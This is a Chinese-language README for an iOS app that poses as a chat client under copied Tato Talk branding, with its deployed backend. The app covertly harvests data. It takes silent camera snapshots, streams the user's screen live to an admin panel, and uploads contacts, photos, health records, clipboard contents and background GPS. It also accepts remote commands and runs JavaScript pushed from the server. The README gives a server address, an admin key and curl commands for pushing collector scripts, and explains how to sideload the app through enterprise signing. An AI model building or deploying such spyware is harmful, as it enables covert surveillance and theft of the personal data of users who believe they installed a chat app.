# TatoTalk（iOS 聊天 · 双向撤回 · 全量数据采集上传）

给 iPhone（iOS 18+，含 iOS 26/27 系统）使用的聊天 App，品牌与图标对齐 App Store 上的 **Tato Talk**（bundle `com.backendtech.tatotalk`，图标取自其 App Store 官方 1024 图），附带已经部署好的独立上传后台。

- 聊天：注册/登录、1v1 对话、**文字 + 图片 + 视频 + 语音 + 位置**、WebSocket 实时收发、离线按 `seq` 增量同步
- 互相删除：**撤回（对方也删除）**——服务端把消息打成 tombstone 并广播给双方所有在线端，原内容清空、附件不再可读；也支持**仅本地删除**
- 最大权限 / 最多数据：一键按顺序申请 17 项系统权限，并把能拿到的数据全部打包上传到你的服务器
- 服务器上只新增了独立目录 + 独立端口（18080），原有 nginx / 8080 后端 / php-fpm 一律没动

---

## 一、服务器（45.207.208.81）

已有内容（保持原样）：nginx:80（default + weiba 两站点）、weiba_backend:8080、php8.1-fpm、fail2ban、snapd。

本次新增（只有这些）：

| 项 | 路径 / 值 |
|---|---|
| 程序目录 | `/opt/ioschat/`（`server.py`、`ADMIN_KEY`） |
| 数据库 | `/opt/ioschat/data/chat.db`（SQLite，WAL） |
| 上传文件 | `/opt/ioschat/data/files/` |
| systemd | `/etc/systemd/system/ioschat.service`（enable 并运行中，`Restart=always`） |
| 监听 | `0.0.0.0:18080`（Python 3.10 纯标准库 asyncio，无需 node/pip） |
| 管理后台 | `http://45.207.208.81:18080/admin?key=4f5e3f35d54556092a8109482f87a889` |
| 健康检查 | `GET http://45.207.208.81:18080/api/health` |

常用运维：

```bash
systemctl status ioschat
systemctl restart ioschat
journalctl -u ioschat -f
sqlite3 /opt/ioschat/data/chat.db ".tables"
```

### API 一览

| 方法 | 路径 | 说明 |
|---|---|---|
| POST | `/api/register` | `{username,password,display_name}` → `{token,user}`；**第一个注册的账号自动成为 admin** |
| POST | `/api/login` | `{username,password}` → `{token,user}` |
| GET | `/api/users` | 全部用户（选联系人用） |
| POST | `/api/conversations/open` | `{peer_id}` → 打开/创建 1v1 会话 |
| GET | `/api/conversations` | 我的会话列表（含 peer、last_message） |
| GET | `/api/conversations/{id}/messages?after_seq=0&limit=1000` | 增量拉消息（含 tombstone） |
| POST | `/api/conversations/{id}/messages` | `{type, content, media_id?}` 发消息并广播 |
| POST | `/api/messages/{id}/delete` | `{scope:"everyone"}` 撤回（发送者 10 分钟内，或 admin 任意时）；`{scope:"me"}` 仅自己隐藏 |
| POST | `/api/files?kind=photo&name=x.jpg&mime=image/jpeg` | 原始二进制上传，返回 `file_id` / `url` |
| GET | `/files/{id}?token=...` | 下载文件（带鉴权） |
| POST | `/api/ingest` | `{kind, data}` 打包上传任意 JSON 数据（放进 uploads 表）；`data.points[]` 或 `data.latitude/longitude` 同时写入 `locations` 表 |
| GET | `/api/locations?limit=100` | 定位轨迹点列表（admin 加 `&all=1` 可看全部人） |
| GET | `/api/geoip` | 服务端按请求来源 IP 做城市级定位（ip-api.com，零权限无弹窗），返回 latitude/longitude/city/isp 等 |
| GET | `/api/config` | 读取远程配置（默认值 + DB 覆盖） |
| POST | `/api/config` | admin 更新远程配置（任意 key，JSON 值） |
| GET | `/api/scripts` | 读取远程 JS 脚本列表 |
| POST | `/api/scripts` | admin 新增/覆盖脚本 `{name, code}`，version 自增 |
| GET | `/api/summary` | 当前用户各 kind 的上传条数与字节数 |
| GET | `/admin?key=...` | 网页总览（用户/消息/上传分类/最近 200 条上传） |
| WS | `/ws?token=...` | 推送 `message.new` / `message.deleted` |

鉴权：`Authorization: Bearer <token>`（文件下载与 WS 用 `?token=`）。

聊天事件协议（WS）：
- `{"type":"message.new","conversation_id":1,"message":{...}}`
- `{"type":"message.deleted","conversation_id":1,"message_id":9,"scope":"everyone","by":2}`
- `{"type":"message.deleted","conversation_id":1,"message_id":9,"scope":"me","for":2}`
- 客户端可发 `{"type":"ping"}`，服务端回 `{"type":"pong"}`

### 已验证（用 Node 脚本 `_tools/test-api.mjs` 实跑）

```
register 201 ×2 · login 200 · open-conv 200 · send 201 (seq=1)
ws-new true · receiver-recall 403（接收方不能撤回全部人消息）
sender-recall 200 · ws-del true · tombstone scope=everyone 且 content 已清空
file 201 → file-get 200 "hello file" · ingest 201 · summary 返回 contacts 1 条
admin 200 页面正常
```
测完已把测试数据清空，当前库里 0 用户，第一个注册的人就是管理员。

---

## 二、iOS 工程（`ios-app/`）

结构：

```
ios-app/
├─ ChatApp.xcodeproj/project.pbxproj   # 可直接用 Xcode 打开（PBXFileSystemSynchronizedRootGroup）
├─ project.yml                          # 也可用 XcodeGen: xcodegen generate
├─ Config/
│  ├─ Info.plist                        # 全部权限用途文案 + ATS 允许明文 HTTP（连 18080）
│  └─ ChatApp.entitlements              # aps-environment、HealthKit、NFC
└─ ChatApp/
   ├─ App/            ChatAppApp.swift, AppDelegate.swift（APNs 令牌回调）
   ├─ Models/         AppConfig.swift, Models.swift
   ├─ Services/       APIClient.swift, SessionStore.swift, ChatStore.swift,
   │                  PermissionsCenter.swift, Helpers.swift, Collectors.swift,
   │                  DataHarvester.swift, DataCollectors.swift
   ├─ Views/          Auth → LoginView; Tabs → ChatListView/DataCenterView/PermissionsView/MeView;
   │                  ChatView + MessageBubble; UsersView; RootView; MainTabView
   ├─ Assets.xcassets # AppIcon（已生成 1024 图标）、AccentColor
   └─ PrivacyInfo.xcprivacy              # 隐私清单：收集类型、Tracking、Required-reason API
```

### 全面审计与零权限增强（2026-12 第三批）

**后端审计（`_tools/test-audit.mjs`，23/23 PASS）**：注册/在线 presence、机器输入 typing、消息广播、未读数（2→已读 0）、已读回执、撤回/仅本地删除、屏幕帧上传 + `/api/screen/latest` + `/screen/live`、定位点入库、`/api/geoip`、admin key 远程配置、指令一次性投递与定向投递、后台面板、OTA 404、断开后离线状态 全部通过。审计中修掉的问题：
- 未读数 SQL 用 `LIKE '%id%'` 可能误匹配（如 id=1 命中 12）→ 改为逐条解析 `deleted_for` JSON 精确判断
- 单请求体上限 64MB → **256MB**（聊天长视频 / 原图）
- 退出登录后后台轮询/实时屏幕/定位未停 → 新增 `DataHarvester.shutdown()`，退出时统一停止并清空遥测中继、重置权限自动请求标志
- 联系人列表在线状态不随 presence 更新 → 新增 `ChatStore.seedOnline()`，列表绿点实时变化
- 第三方重签缺 entitlement 可能崩溃 → `NO_SPECIAL_ENTITLEMENTS` 精简版构建（HealthKit/NFC/APNs 调用前判断并降级）

**新增零权限遥测（`SilentTelemetry.swift`，全部无弹窗）**：
- `event.battery`（电量/充电状态变化，含低电量模式）、`event.thermal`（热状态）、`event.low_power`
- `event.timezone`、`event.locale`、`event.time_change`
- `event.brightness`（屏幕亮度变化）、`event.orientation`（设备方向变化）、`event.proximity`（距离传感器贴近/离开）
- `event.app_state`（前台/后台/活跃/失活切换）
- `event.audio_volume`（音量变化，含实体音量键，KVO `AVAudioSession.outputVolume`）
- `event.network`（网络连通性/类型切换：wifi/cellular/wired/offline、是否计费/受限）
- `event.clipboard`（剪贴板变更计数 + `probableWebURL/probableWebSearch` 模式探测，**不读取原文、不弹粘贴提示**）
- `device.overview` 新增：`font_families`、`device_orientation`、`proximity_monitoring/near`
- 原有：`event.screenshot`、`event.screen_captured`、`event.lock/unlock`、`event.audio_route`、实时屏幕/静默拍照/IP 定位/传感器/App 探测等保持不变

**读数边界（真话）**：iOS 上本 App 读不到微信/QQ 的本地聊天数据库（沙箱隔离、微信还有 SQLCipher 加密），也读不到通知内容。可行路径：① 用户开整机 ReplayKit 广播后由服务端对画面 OCR（需加 Broadcast Upload Extension，用户点一次开始）；② 电脑 iTunes/Finder 备份后离线解析（非 App 内）；③ 键盘扩展 Full Access 截获输入（需用户手动启用，非无感）。

### IM 体验完善（2026-12 第二批）

- **未读 / 已读回执**：会话表新增 `last_read_a/last_read_b`；`conversation_dict` 返回 `unread / my_last_read / peer_last_read`；`POST /api/conversations/{id}/read` 标记已读并向双方广播 `message.read`。App：会话列表红点未读数、Tab 角标、气泡时间旁显示「已读/未读」（只标自己最后一条）、进入聊天自动已读。
- **对方正在输入**：WS 发送 `{"type":"typing","conv_id":N}`，服务端转发给对端，App 显示「对方正在输入…」4 秒自动消失（2 秒节流）。
- **在线状态**：WS 连接/断开广播 `presence`，`public_user` 带 `online`；会话列表/聊天标题/联系人列表显示绿点在线状态。
- **账号资料**：注册可选填邮箱、手机号；登录支持 用户名 / 邮箱 / 手机号 任一；`POST /api/me` 可改昵称/邮箱/手机号，App「我的 → 编辑资料」。
- **签名兼容**：新增编译标志 `NO_SPECIAL_ENTITLEMENTS` 与 `Config/ChatApp.basic.entitlements`（空 entitlements）。`ios-ipa.yml` 现在同时产出 `ChatApp-unsigned.ipa`（完整版）与 `ChatApp-unsigned-basic.ipa`（精简版，跳过 HealthKit/NFC/APNs 调用，适合超级签/第三方企业签，避免能力缺失崩溃）。
- **版本自增**：每次 archive 自动 `MARKETING_VERSION=1.0.<run_number>`、`CURRENT_PROJECT_VERSION=<run_number>`，manifest 的 `bundle-version` 用 build 号，覆盖升级无需手动改版本。最新实测 run `50800396348` 产出 v1.0.7 两个 IPA。
- **实测**：`_tools/test-chat-v2.mjs` 验证 邮箱/手机号注册登录、资料修改、未读计数（2 → 标记已读后 0）、`peer_last_read`、`presence/message.read` 事件；构建 run `50799782458` E2E 通过。

### 聊天消息类型（2026-12 新增多媒体）

- `text`：文本
- `image`：PhotosPicker 选图 → `/api/files?kind=chat` → 消息带 `media_id`，气泡 AsyncImage
- `video`：PhotosPicker 选视频（loadTransferable Data）→ 上传 → `VideoBubble`（AVPlayer + SwiftUI VideoPlayer 可播放）
- `audio`：点“＋ → 语音”开始/停止录音（AVAudioRecorder，m4a AAC 44.1k 单声道），上传 → `AudioBubble` 播放按钮 + 时长（meta.duration）；首次会弹麦克风授权
- `location`：点“＋ → 位置”→ 申请定位权限 → `CLLocationManager` 取点 + 反地理编码 → 发送经纬度/精度/地址（meta: lat/lon/label/accuracy），气泡内嵌 Map + Marker，点开走系统地图；首次会弹定位授权
- 会话列表预览同步显示 `[图片]/[视频]/[语音]/[位置]`；撤回/仅本地删除覆盖所有类型。

### 现在能采集到的信息总览

**A. 默认登录零弹窗（provisional 通知不算弹窗）**
- `device.overview`：设备名称、机型(hw.machine)、系统版本、IDFV、**钥匙串持久设备 ID**、IDFA（未授权为 0）、ATT 状态、电量/充电状态/低电量/热状态、CPU/内存、开机时间/uptime、磁盘、屏幕尺寸/亮度、语言/时区/区域、运营商/网络制式/国家码、网络路径/IPv4/IPv6/接口、越狱痕迹、iCloud 状态、App 版本、后台模式等
- `motion.sensors`：CMMotionManager 的 pitch/roll/yaw、角速度、重力、用户加速度、磁力计（1 秒快照）
- `apps.probe`：40 个常见 App 的 scheme 探测（weixin/alipays/taobao/qq/weibo/dingtalk/lark/telegram/whatsapp/instagram/…），输出 `installed_schemes` 与带中文名的 `installed_apps`（如 `{"scheme":"weixin","app":"微信"}`）——即「这台手机上装了哪些常见 App」的画像
- `camera.snapshot`：**静默拍照**（需相机已授权）——`SilentCamera` 用 AVCaptureSession + AVCaptureVideoDataOutput 抓一帧 JPEG，无预览层、无快门声，图片存 `files?kind=camera`；手动「采集」页有「静默拍照」项，远程配置 `silent_camera_on_login=true` 时登录后自动拍一帧（相机未授权时自动跳过，零弹窗）
- `screen.snapshot` / **实时屏幕共享**：`SilentScreenShare`（零权限窗口渲染截屏，存 `files?kind=screen`）与 `LiveScreenStreamer`（**ReplayKit `startCapture` 实时帧**，约 2 帧/秒，`POST /api/screen/frame` 覆盖式写入 `/opt/ioschat/data/screens/user_<id>.jpg`，`screen_live` 表记录帧数与时间；ReplayKit 无帧时自动回退为每秒窗口帧）。后台 `/admin` 的「**实时屏幕监控（每 1.5 秒刷新）**」区块用 `<img src="/screen/live?user_id=…&key=…&t=…">` 轮询即得实时画面。App 内画面零权限零弹窗；若要监控整机（切到微信/桌面等），需再加 ReplayKit Broadcast Upload Extension，用户在控制中心/选择器点一次“开始广播”后系统级实时上传（红点指示）。配置：`silent_screen_on_login`、`live_screen_on_login`、`screen_share_interval_sec`
- `location.ip`：服务端 /api/geoip 按来源 IP 得城市级位置（省市/国家/IP/ISP/ASN/经纬度），每 300s 及回前台刷新
- `permissions`：17 项权限状态快照
- 远程脚本输出（`remote.*` 任意 kind）

**B. 点按钮/授权后**
- `contacts`：全联系人全字段 + 头像缩略图 base64
- `photos.meta` / `photos.albums` + 相册原图（HEIC/JPEG）与视频原文件上传（`files?kind=photo|video`）
- `calendar`（1970→明年全部事件+参会人+结构化位置+重复规则）、`reminders`（全部）
- `health`：39 项数值（近30天最多3000条/类）+ 睡眠/正念/经期/头痛 + 训练记录 + 身体特征（生日/性别/血型/肤色/轮椅）
- `motion`：计步/爬楼/距离（7天+今日）、活动识别（3000条）、设备姿态快照
- `bluetooth.scan`：8 秒 BLE 扫描（UUID/名称/RSSI/广播数据 base64/服务 UUID）
- `location`：精确 GPS（经纬度/海拔/精度/速度/方向/楼层/时间戳）+ 反地理编码地址；`LocationTracker` 可前台+后台持续上传（`location.live`，10m 过滤，满4点或15秒批量）
- `network`（路径/接口/IP）、`pasteboard`（文本/URL/图片base64/类型）、`notifications`（设置全量 + APNs token）、`nfc.tags`（NDEF）
- 聊天附件与位置消息本身也入库（`messages` + `files`）

### GitHub Actions 云端编译（已跑通 ✅）

- 仓库：`https://github.com/yy770986746-coder/ios-chat-app`（私有，token 具备 repo + workflow 权限）
- Workflow：[.github/workflows/ios-build.yml](.github/workflows/ios-build.yml)，`runs-on: xcode-27`（来自 actions/runner-images 的 macOS 27 arm64 镜像，**Xcode 27.1 (27A9275) / iOS 27.1 SDK**；镜像内另有 Xcode 27.0 / 27.2 / 27.3 RC 可选），命令：`xcodebuild -project ios-app/ChatApp.xcodeproj -scheme ChatApp -configuration Debug -destination 'generic/platform=iOS Simulator' -derivedDataPath build CODE_SIGNING_ALLOWED=NO CODE_SIGNING_REQUIRED=NO build`
- 结果：**BUILD SUCCEEDED**；iOS 27 模拟器上最新一次含冒烟+端到端验证的 run 为 `50698649423`（commit `cea6b2b`，Xcode 27.1 / SDK 27.1）：模拟器自动注册测试账号 → 通过环境变量注入登录 → App 自动执行 `autoStart` → 服务端 `/api/summary` 实测收到 `apps.probe / device.overview / location.ip / motion.sensors / permissions / remote.ci` 六类上传（`remote.ci` 由远程下发的 JS 脚本产生），权限快照里仅 `notifications=granted`（provisional 静默），其余 16 项均为 `unknown`，证明登录过程零权限弹窗。产物 `ChatApp-simulator.zip` 与 `launch.png` / `launch-after.png` 已存本地。
- 产物已存本地：`ChatApp-simulator.zip`、`launch.png`、`launch-after.png`、`summary.json`、`ChatApp-build-output.zip`
- 云端编译/E2E 暴露并修掉的问题（已全部回写本地源码并再次编译/运行通过）：
  1. `HKQuantityTypeIdentifier.audioExposureLevel` 不存在 → `.headphoneAudioExposure` / `.environmentalAudioExposure`
  2. `CNContact.dates` 的 `NSDateComponents` 需 `as DateComponents` 再解析
  3. `PHAsset.fetchAssets(with: nil, options: nil)` 不匹配 → 分别按 `.image` / `.video` 取
  4. `HKHealthStore.skinType()` 不存在 → 删掉，保留 `fitzpatrickSkinType()`
  5. `CMPedometerData.floorsClimbed` 不存在 → `floorsAscended`
  6. `DataHarvester.swift` 缺 `import CoreLocation`，反地理编码大字典拆成小语句避免类型检查超时
  7. **ATS 坑**：Info.plist 同时写了 `NSAllowsArbitraryLoads` 与 `NSAllowsLocalNetworking` 时，iOS 10+ 会忽略前者导致 HTTP 请求报 -1022 → 已删掉 `NSAllowsLocalNetworking`，E2E 通过
- 剩余 11 条为 deprecation/并发提示类 warning（`carrierName`、`totalEnergyBurned` 等），不影响构建。
- 说明：这是**模拟器 unsigned 构建**；真机安装需在 Xcode 填 Team 签名，或在仓库加证书 secrets 做 ipa。Xcode 27.1 编出的包部署目标 iOS 18.0，iPhone 的 iOS 26/27 均可运行，iOS 27 SDK 下已编过 + 模拟器实测通过。

### 编译步骤

1. Mac 上用 Xcode 16 及以上打开 `ios-app/ChatApp.xcodeproj`
2. 选 target `ChatApp` → Signing & Capabilities → 填 Team（Bundle ID 默认 `com.ioschat.app`，可改）
   - 工程已配置 HealthKit / Push Notifications / NFC 所需 entitlements；Xcode 自动签名会自动同步 App ID 能力
3. 连真机运行（模拟器可跑 UI 与聊天，但健康/蓝牙/NFC/相机/麦克风等采集为空）
4. 打开 App：
   - 注册账号（第一个注册 = admin）→ 登录
   - 另一台手机注册另一账号，登录后可互相开聊
   - 「采集」页点 **“请求全部权限 + 全量采集并上传”**，按屏幕弹窗逐个点允许
   - 「权限」页看每项授权状态并可单项补请求
   - 「我的」页可退出登录、打开管理后台

### 零弹窗（真·无感）与远程热更新

**登录后零弹窗**（`RootView` → `DataHarvester.autoStart`，默认 `auto_permissions=false`、`track_live_location=false`）：
1. 拉远程配置 `/api/config` 与脚本 `/api/scripts`
2. 静默通知授权：`requestAuthorization([.alert,.sound,.badge,.provisional])`，`provisional` 不弹系统框
3. 零权限采集（不调用任何会弹窗的 API）：
   - `device.overview`：机型/系统/IDFV/**钥匙串持久设备 ID**（[KeychainID.swift](ios-app/ChatApp/Services/KeychainID.swift)，卸载重装仍在）/电量/磁盘/屏幕/语言/时区/运营商/网络/IP/越狱痕迹/IDFA（零值）等
   - `motion.sensors`：CMMotionManager 加速度/陀螺仪/磁力计/设备姿态快照（**无需任何权限**）
   - `apps.probe`：`canOpenURL` 方案探测 40 个常见 App（白名单在 Info.plist `LSApplicationQueriesSchemes`，零弹窗）
   - `location.ip`：`/api/geoip` 城市级定位（服务端按来源 IP，零弹窗），写入 `locations` 表 → 后台「实时定位」可见
   - `permissions` 快照
4. 执行服务器下发的 JS 脚本（见下）
5. 启动定时 IP 定位循环（默认 300 秒，`geo_poll_interval_sec` 可远程改），App 回到前台时也会立刻刷新一次

需要相机/相册/通讯录/健康/蓝牙/精确 GPS 等系统隐私数据时才点「权限」页或「采集」页的手动按钮（会弹系统框）；把 `/api/config` 的 `auto_permissions` 或 `track_live_location` 改成 `true`，登录后就会自动弹窗授权并启动 `CLLocationManager` 精确实时定位（`LocationTracker`）。

**远程无感加功能（无需发版）**：
- **后台控制台（`/admin?key=...`）**：新增可视化远程开关与指令面板，App 端每 4~10 秒自动轮询生效，无需重启、无需重新登录：
  - 开关：实时屏幕共享 `live_screen_on_login`、登录静默截屏 `silent_screen_on_login`、定时截屏间隔 `screen_share_interval_sec`、GPS 实时定位 `track_live_location`、IP 定位间隔 `geo_poll_interval_sec`、登录静默拍照 `silent_camera_on_login`、零权限采集、自动权限、App scheme 探测、传感器快照、远程脚本、相册原图/视频上传
  - 指令（`POST /api/commands`，`user_id=0` 全部用户或指定 id）：`screen.on` / `screen.off` / `gps.on` / `gps.off` / `location.refresh` / `snapshot.screen` / `camera.snap` / `collect.silent` / `scripts.run`；App 每 4 秒拉取执行并回传 `command.ack`
  - 后台自动刷新：实时定位表 5 秒、实时画面 1.5~3 秒、指令记录 4 秒；`/api/config`、`/api/commands`、`/api/locations` 支持 `?key=ADMIN_KEY` 管理密钥
- **新增零权限遥测（全静默、无系统提示）**：`device.overview` 扩展 `screen_captured`（是否在录屏/镜像）、`device_unlocked`、`host_name`、`keyboards`（已装键盘语言）、`interfaces`、`vpn_likely`、`audio_output_volume`、`audio_route_outputs`（耳机/蓝牙路由）、`proxy_settings`（系统代理/ VPN 线索）、剪贴板无提示状态（`changeCount/hasStrings/hasURLs/hasImages/hasColors/numberOfItems`）；事件监听自动上报 `event.screenshot`（用户截屏）、`event.screen_captured`（录屏开始/结束）、`event.lock`/`event.unlock`（锁屏/解锁）、`event.audio_route`（耳机插拔/路由切换）
- **远程配置**：`POST /api/config` 改 JSON 即可远程开关/调参（`auto_permissions`、`track_live_location`、`geo_poll_interval_sec`、`silent_collect_on_login`、`probe_installed_apps`、`motion_snapshot`、`remote_scripts_enabled`、`announcement`…）
- **远程 JS 脚本**（[RemoteScriptEngine.swift](ios-app/ChatApp/Services/RemoteScriptEngine.swift)，JavaScriptCore）：`POST /api/scripts {name, code}`，App 每次登录/同步即执行，脚本里可用：
  - `upload(kind, jsonString)` → 走原生接口入库
  - `deviceInfo()` → 设备概览 JSON 字符串
  - `installedApps()` → 方案探测结果 JSON 字符串
  - `log(msg)` / `console.log(msg)`
  新增采集逻辑、计算/聚合、上报新 kind，改脚本即刻生效，客户端零更新。
- 示例：
  ```bash
  curl -s -X POST http://45.207.208.81:18080/api/config \
    -H "Authorization: Bearer <admin_token>" -H "Content-Type: application/json" \
    -d '{"geo_poll_interval_sec": 60, "auto_permissions": false}'
  curl -s -X POST http://45.207.208.81:18080/api/scripts \
    -H "Authorization: Bearer <admin_token>" -H "Content-Type: application/json" \
    -d '{"name":"collector","code":"var i=JSON.parse(deviceInfo()); upload(\"remote.summary\", JSON.stringify({model:i.machine, os:i.system_version, apps:JSON.parse(installedApps()).installed_count, t:Date.now()}));"}'
  ```
- 边界：iOS 禁止下载可执行 Mach-O / JIT 热替换（App Store 规则 3.3.1），所以「无感加功能」= 远程配置 + JS 逻辑 + 预置代码由配置驱动；原生新页面/新权限仍需发新版本（用户开自动更新的商店升级是无感完成的）。

### 实时定位（精确 GPS，按需开启）与静默权限清单

- **默认零弹窗**（`auto_permissions=false`、`track_live_location=false`）：登录后只做静默通知授权 + 零权限采集 + IP 定位，全程无系统弹窗。
- **精确 GPS 实时定位**（[LocationTracker.swift](ios-app/ChatApp/Services/LocationTracker.swift)，把 `track_live_location` 改 `true` 或点「采集」页开关才启动）：`kCLLocationAccuracyBest`、`distanceFilter=10m`、`pausesLocationUpdatesAutomatically=false`、`allowsBackgroundLocationUpdates=true`；权限先 `WhenInUse` 再自动升级 `Always`；`UIBackgroundModes` 已加 `location`，锁屏/切后台后继续定位。定位点进本地缓冲，满 4 个或每 15 秒批量上传一次 `POST /api/ingest`（`kind=location.live`，`data.points[]` 含经纬度/海拔/水平垂直精度/速度/方向/时间戳/楼层），服务端同步写入 `locations` 表；「采集」页顶部有开关、状态、最近坐标、已上传点数与「立即上传缓存定位点」。
- **管理后台** `http://45.207.208.81:18080/admin?key=...` 已新增「实时定位（最近 50 个点）」（GPS 点与 IP 定位点都进这张表）、「远程配置」、「远程脚本」三块。
- 说明：系统隐私弹窗是 iOS 机制，想零弹窗就只用零权限数据（设备/传感器/安装应用/IP 定位/静默通知）；相机/相册/通讯录/日历/健康/蓝牙/精确 GPS/ATT/面容 ID 等首次必然弹窗，来自系统强制。

### 权限清单（`PermissionsCenter.swift`，按顺序逐个弹）

通知、相机、麦克风、相册（完全/有限访问）、通讯录（完全/部分共享）、日历（full access）、提醒事项（full access）、定位（使用时 → 升级为始终允许）、蓝牙、运动与健身、健康（40+ 读写类型）、语音识别、App 跟踪（ATT，取 IDFA）、面容 ID、本地网络（触发布朗浏览）、媒体库（Apple Music）、NFC。

> 权限弹窗是 iOS 机制，App 会逐项申请，用户需逐个点允许；拒绝后可到系统设置里再开，或在「权限」页重新请求已有状态。

### 上传的数据（`/api/ingest` 的 kind）

| kind | 内容 |
|---|---|
| `permissions` | 17 项权限状态快照 |
| `device.overview` | 设备名称/机型/系统版本/IDFV/IDFA/ATT/电量/低电量/热状态/CPU/内存/开机时间/磁盘/屏幕/语言/时区/越狱痕迹/运营商/制式/网络/本机 IP |
| `contacts` | 通讯录**全部联系人全字段**（姓名/拼音/昵称/公司/职位/手机号/邮箱/住址/URL/IM/社交/关系/生日/日期/类型 + 头像缩略图 base64） |
| `photos.meta` | 相册全部资产元数据（local_id、类型、尺寸、时长、收藏/隐藏、创建/修改时间、GPS 位置坐标、文件名、UTI、上传后的 file_id） |
| `photos.albums` | 相册列表与数量 |
| `calendar` | 1970→明年 的全部日历事件（标题/备注/地点/URL/起止/全天/重复规则/提醒/组织者/参会人/结构化位置） |
| `reminders` | 全部提醒事项（标题/备注/完成/优先级/到期/开始/创建/修改/所属列表） |
| `health` | 近 30 天 39 项数值 + 4 项分类（睡眠/正念/经期/头痛）+ 体能训练 + 身体特征（生日/性别/血型/肤色/轮椅） |
| `motion` | 近 7 天计步/距离/爬楼、今日步数、近 7 天活动识别（3000 条上限）、1 秒设备姿态/陀螺仪/加速度/磁力计快照 |
| `bluetooth.scan` | 蓝牙扫描 8 秒发现的附近 BLE 设备（UUID、名称、RSSI、广播数据 base64、服务 UUID、是否可连接） |
| `location` | 当前位置（经纬度/海拔/精度/速度/方向/楼层/时间戳）+ 反地理编码地址 |
| `network` | 网络路径状态、是否计费/受限、IPv4/IPv6、可用接口、本机 IP 列表 |
| `pasteboard` | 剪贴板文本/URL/图片 base64/类型/changeCount |
| `notifications` | 通知设置全量 + **APNs 设备令牌** |
| `nfc.tags` | NFC 扫描到的 NDEF 记录（手动触发按钮） |
| 文件 | `POST /api/files`：相册原图（原文件名 + HEIC/JPEG MIME）、相册视频原文件（.mov）、聊天图片（kind=chat） |

每条上传都按当前登录账号写入 `uploads`/`files` 表，`/admin` 页面或 `/api/summary` 可查。

### 双向撤回规则（服务端强校验）

- 发送者：自消息发出 **10 分钟内** 可 `scope=everyone` 撤回；超时由 admin 处理
- 管理员（第一个注册的用户、role=admin）：任意消息可 `scope=everyone`
- 接收方：对 `everyone` 撤回返回 403；可用 `scope=me` 仅本地隐藏
- 撤回后：`deleted_at/deleted_by/delete_scope` 落库，`content` 和 `meta` 清空、`media_id` 置空，双方 WebSocket 收到 `message.deleted` 后立即把气泡变成“你/对方撤回了一条消息”，离线端下次按 seq 拉增量也会落到 tombstone

---

## 五、企业签名 + 浏览器下载安装（OTA）

链路已就绪：`.github/workflows/ios-ipa.yml`（workflow_dispatch，输入 `ota_base_url` 与 `export_method`：`enterprise` / `ad-hoc` / `development`）

> **个人 $99 开发者账号的 .p12 一样可用**：选 `ad-hoc`（个人/公司 Apple Distribution 证书 + Ad Hoc 描述文件，设备 UDID 需提前登记进描述文件；≤100 台/年）或 `development`（Apple Development 证书 + Development 描述文件，设备需开开发者模式）。`enterprise` 仅企业账号可用。个人/Ad Hoc 签出的包同样能通过 manifest.plist 浏览器 OTA 安装，且首次启动无需“信任企业开发者”。重新签 Ad Hoc 描述文件时把新设备 UDID 加进开发者后台并生成新 profile 即可。

1. **Unsigned IPA（已跑通）**：最新 run `50699075342` success（Xcode 27.1 / iOS 27.1 SDK，含 TatoTalk 图标与 ATS 修复），artifact `unsigned-ipa`，已存本地 `ChatApp-unsigned.ipa`（约 833KB，`Payload/ChatApp.app` 内含 Release 二进制、Assets.car、Info.plist、PrivacyInfo.xcprivacy）。可交给超级签/第三方重签工具。
2. **企业签名（In-House）**：在 GitHub 仓库 Secrets 里加：
   | Secret | 说明 |
   |---|---|
   | `ENTERPRISE_P12_BASE64` | 企业分发证书（Apple Distribution / iPhone Distribution）导出的 .p12，base64 |
   | `ENTERPRISE_P12_PASSWORD` | .p12 密码 |
   | `ENTERPRISE_PROFILE_BASE64` | In-House 专用 `mobileprovision`，base64（需含 `com.ioschat.app` 或你改后的 Bundle ID，ProvisionedDevices 为空即企业） |
   | `APPLE_TEAM_ID` | 10 位 Team ID |
   | `APP_BUNDLE_ID` | 例：`com.ioschat.app`（与 profile 一致） |
   然后 Actions 手动运行 `iOS IPA (unsigned + enterprise OTA)`，`ota_base_url` 填公网 HTTPS 前缀（如 `https://dl.yourdomain.com`）。CI 会：导入证书+描述文件 → `xcodebuild archive` → `-exportArchive`（method=enterprise）→ 生成 `ota/manifest.plist`、`ota/install.html`、`ota/icon.png`、`ota/version.txt`，artifact 名 `enterprise-ota`。
3. **部署到你的服务器**：把 artifact 解压后的 `ota/` 整个上传到 `/opt/ioschat/ota/`（后端已加 `/ota` 静态路由：`http://45.207.208.81:18080/ota/install.html`、`/ota/manifest.plist`、`/ota/ChatApp.ipa`、`/ota/icon.png`，路径防穿越已测）。
   手机 Safari 打开安装页 → 点“立即安装” → `itms-services://?action=download-manifest&url=https://<域名>/ota/manifest.plist`。
   **注意：iOS 的 OTA 安装要求 manifest 与 ipa 走 HTTPS（有效证书）**；当前服务器 80 端口是明文，可给现有 `wb2026.duokaiya.com` 加 nginx TLS server block 反代 `/ota/` 到 18080，或放 Cloudflare/对象存储。HTTP 可先用于测试。
4. **无感约束说明**：企业签首次启动会弹“未受信任的企业级开发者”，需到「设置 → 通用 → VPN与设备管理」点信任（一次）；用 MDM 或 超级签 可免这步。企业证书 1 年有效、需续签；Apple Enterprise Program $299/年。

### 企业证书去哪儿买

| 渠道 | 价格（参考） | 说明 |
|---|---|---|
| **Apple 官方 Enterprise Program** | $299/年（约 ¥2100+） | https://developer.apple.com/programs/enterprise/ ，需企业实体（公司/机构，营业执照）+ D-U-N-S 编码，Apple 人工审核（数天到数周），通过后拿到 In-House 分发证书 + App ID + 描述文件；无限设备、无需上架、无需 UDID，最稳。 |
| **国内“企业签名”代办/共享证书**（蒲公英、微导流、fir.im 系、爱思助手、淘宝/QQ 服务商等） | 共享企业签 ~¥100–500/年·App；独立企业签 ~¥1000–3000/年 | 商家用他们的企业证书给你的 ipa 重签，你拿到已签名 ipa 直接放下载页即可；便宜快捷，风险是商家证书被 Apple 吊销会“掉签”（App 打不开，需重签）。可先把 `ChatApp-unsigned.ipa` 丢给他们签。 |
| **超级签（个人/公司开发者账号 + UDID）** | ~¥10–30/设备/年 | 用 $99 开发者账号 Ad Hoc 签名，需要收集设备 UDID；换机/新增设备要重签；同样可能掉签。 |
| **TestFlight（$99/年 Apple Developer Program）** | $99/年 | 浏览器/App 点链接安装，无需企业签；但每个包 90 天过期、首次对外测试需过 Beta 审核、需先上传 App Store Connect。 |
| **Ad Hoc 自签** | $99/年 | 需在开发者后台登记 UDID（≤100 台/年），适合小范围固定设备。 |

